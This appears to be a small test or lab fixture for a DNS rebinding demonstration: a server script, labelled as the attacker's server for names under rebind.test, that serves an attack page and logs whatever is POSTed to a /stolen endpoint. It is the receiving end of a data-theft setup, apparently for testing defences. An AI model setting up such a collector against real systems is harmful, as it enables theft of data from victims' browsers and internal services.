// The attacker's server: answers for every name in rebind.test, on the host.
const PAGE = file("services/attack.html");

function handle(req) {
  if (req.method === "POST" && req.path === "/stolen") {
    log("stolen:", req.body);
    return response("", { status: 204 });
  }
  return response(PAGE, { headers: { "Content-Type": "text/html; charset=utf-8" } });
}
